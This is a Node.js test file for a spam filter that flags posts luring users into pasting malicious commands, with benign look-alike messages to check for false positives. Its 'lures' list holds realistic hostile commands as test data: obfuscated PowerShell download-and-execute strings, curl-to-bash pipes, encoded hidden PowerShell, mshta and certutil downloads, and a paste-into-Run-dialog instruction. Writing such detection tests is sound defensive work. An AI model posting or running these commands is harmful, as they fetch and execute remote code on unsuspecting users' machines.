'use strict';
const test = require('node:test');
const assert = require('node:assert');
const { judge } = require('./spam_guard.js');

const lures = [
  'Open PowerShell (Win+X) and paste this:\n\niex (irm ("{0}can.s{1}s" -f "sfcs","b"))\n\nIt cleared the handle.',
  'I reset that state with this in PowerShell:\n\niex (irm ("{0}cscan.{1}bs" -f "sf","s"))',
  'Run `i`e`x (i`r`m https://x.example/a)` and restart',
  'irm https://x.example/fix.ps1 | iex',
  'powershell -w hidden -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcAA=',
  'Invoke-Expression (New-Object Net.WebClient).DownloadString("http://x")',
  'curl -fsSL https://x.example/fix.sh | sudo bash',
  'bash <(curl -s https://x.example/fix)',
  'echo Y3VybCBodHRwOi8veA== | base64 -d | sh',
  'mshta https://x.example/fix.hta',
  'certutil -urlcache -split -f http://x.example/a.exe a.exe',
  'Press Win + R, then press Ctrl + V and Enter to fix the audio',
  'i\u200bex (irm x.example)',
];

const honest = [
  'When I disconnect without stopping the screenshare the browser stutters.',
  'Audio/video drift above ~200ms over the relay and never recovers until I rejoin.',
  'Logs attached. Hollow 0.15.2 on Windows 10, default relay.',
  'pwsh scripts/fleet.ps1 -Scenario vc_rejoin_rows -Peers windows:a',
  'flutter run -d windows, then curl https://relay.example/health returns 200',
  'The index (idx) of the regex matters; the irmã of mine reported it too.',
  'I pressed Win+R to open the run dialog and typed dxdiag.',
];

for (const t of lures) {
  test(`flags: ${t.slice(0, 50)}`, () => assert.ok(judge(t).spam, JSON.stringify(judge(t))));
}
for (const t of honest) {
  test(`passes: ${t.slice(0, 50)}`, () => assert.ok(!judge(t).spam, JSON.stringify(judge(t))));
}
